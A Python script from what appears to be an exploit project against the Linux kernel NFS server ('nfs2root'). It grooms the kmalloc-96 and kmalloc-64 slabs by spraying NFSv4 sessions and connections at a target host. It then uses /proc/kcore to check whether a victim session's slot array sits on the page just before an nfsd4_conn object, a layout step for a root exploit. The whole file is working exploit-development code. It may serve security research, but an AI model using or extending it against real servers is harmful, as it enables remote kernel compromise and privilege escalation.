#!/usr/bin/env python3
"""probe_fresh.py -- can the victim's conn slab be the page after its slots?

Aligns both kmalloc-96 and kmalloc-64 to a page boundary, then creates one
42-slot victim session (one fresh kmalloc-96 page) whose alloc_conn() should
start a fresh kmalloc-64 page.  With the /proc/kcore oracle we then measure
the page delta between the slot array and the nfsd4_conn.

The sysfs slab counters are a lab instrument; the blind exploit cannot use
them, but this tells us whether the layout is achievable at all.

usage: sudo python3 probe_fresh.py [host] [port] [rounds]
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import nfs2root_final as F                        # noqa: E402
from kcore import KCore                           # noqa: E402
from probe_adj import SE_SESSIONID, SE_CONNS, SE_SLOTS, scan   # noqa: E402

SLOTS = 42
OPS96 = 42
OPS64 = 64


def slabs(name):
    try:
        with open("/sys/kernel/slab/%s/slabs" % name) as fh:
            return int(fh.read().split()[0])
    except OSError:
        return -1


def find_session(kc, sid):
    for va in scan(kc, sid):
        cand = va - SE_SESSIONID
        if cand < 0xffff800000000000:
            continue
        try:
            s0 = struct.unpack("<Q", kc.read(cand + SE_SLOTS, 8))[0]
            head = struct.unpack("<QQ", kc.read(cand + SE_CONNS, 16))
        except ValueError:
            continue
        if not (0xffff800000000000 <= s0 < 0xffffc90000000000):
            continue
        if head[0] == cand + SE_CONNS or \
                0xffff800000000000 <= head[0] < 0xffffc90000000000:
            return cand, head[0], head[1]
    return None, None, None


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    rounds = int(sys.argv[3]) if len(sys.argv) > 3 else 2

    nf = F.NFS(host, port)
    owner = b"fresh-" + os.urandom(6).hex().encode()
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(owner) + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    nf.call(F.compound(b"", [F.create_session(clid, 1, F.CACHED, 1)]))
    seq = [1]

    def nextcs():
        seq[0] += 1
        return seq[0]

    def new_session(sl):
        r = nf.call(F.compound(b"", [F.create_session(clid, nextcs(), F.CACHED, sl)]))
        st, o = F.walk(r)
        if not o or o[0][1]:
            raise RuntimeError("CREATE_SESSION(%d) failed (%s)" % (sl, st))
        return r[o[0][2]:o[0][2] + 16]

    socks = []

    cseq = [0]

    def conn_spray(n):
        for _ in range(n):
            s = F.NFS(host, port)
            cseq[0] += 1
            rr = s.call(F.compound(b"", [F.sequence(carrier, cseq[0], 0, 0)]))
            st, o = F.walk(rr)
            if st != 0 or not o or o[0][1]:
                s.s.close()
                return
            socks.append(s)

    # carrier for conn-only sprays
    r = nf.call(F.compound(b"", [F.create_session(clid, nextcs(), F.CACHED, 1)]))
    st, ops = F.walk(r)
    carrier = r[ops[0][2]:ops[0][2] + 16]

    kc = KCore()
    for rnd in range(rounds):
        # 1) fill kmalloc-96 to a page boundary
        prev = slabs("kmalloc-96")
        for _ in range(OPS96 * 3):
            new_session(1)
            cur = slabs("kmalloc-96")
            if cur > prev:
                break
            prev = cur
        for _ in range(OPS96 - 1):
            new_session(1)
        # 2) fill kmalloc-64 to a page boundary
        prev = slabs("kmalloc-64")
        for _ in range(OPS64 * 3):
            conn_spray(1)
            cur = slabs("kmalloc-64")
            if cur > prev:
                break
            prev = cur
        for _ in range(OPS64 - 1):
            conn_spray(1)
        # 3) victim: 42 slots -> one fresh kmalloc-96 page, then its conn
        sid = new_session(SLOTS)
        sess, head, prevp = find_session(kc, sid)
        if sess is None:
            print("[!] round %d: session not found" % rnd)
            continue
        slots = [struct.unpack("<Q", kc.read(sess + SE_SLOTS + 8 * i, 8))[0]
                 for i in range(SLOTS)]
        pages = sorted(set(p & ~0xfff for p in slots))
        conn = head
        cpage = conn & ~0xfff
        delta = (cpage >> 12) - (max(pages) >> 12)
        print("[*] round %d: %s slots@%s conn=%#x page delta=%+d (s96=%d s64=%d)"
              % (rnd, sid.hex(), ",".join("%#x" % p for p in pages), conn,
                 delta, slabs("kmalloc-96"), slabs("kmalloc-64")))
        nxt = max(pages) + 0x1000
        raw = kc.read(nxt, 0x1000)
        sig = sum(1 for o in range(0, 0x1000, 0x40)
                  if kc_conn_ok(raw[o:o + 0x40]))
        print("    next page %#x: %d/%d nonzero, %d conn-like"
              % (nxt, sum(1 for b in raw if b), 0x1000, sig))
        if delta == 1:
            print("[+] adjacency achieved: conn page directly follows slot page")
            return 0
    print("[!] no adjacency in %d rounds" % rounds)
    return 5


def kc_conn_ok(raw):
    xp = struct.unpack_from("<Q", raw, 0x10)[0]
    ses = struct.unpack_from("<Q", raw, 0x30)[0]
    cb = struct.unpack_from("<Q", raw, 0x28)[0]
    return (0xffff800000000000 <= xp < 0xffffc90000000000 and
            0xffff800000000000 <= ses < 0xffffc90000000000 and
            F.MODLO <= cb < F.MODHI)


if __name__ == "__main__":
    sys.exit(main())
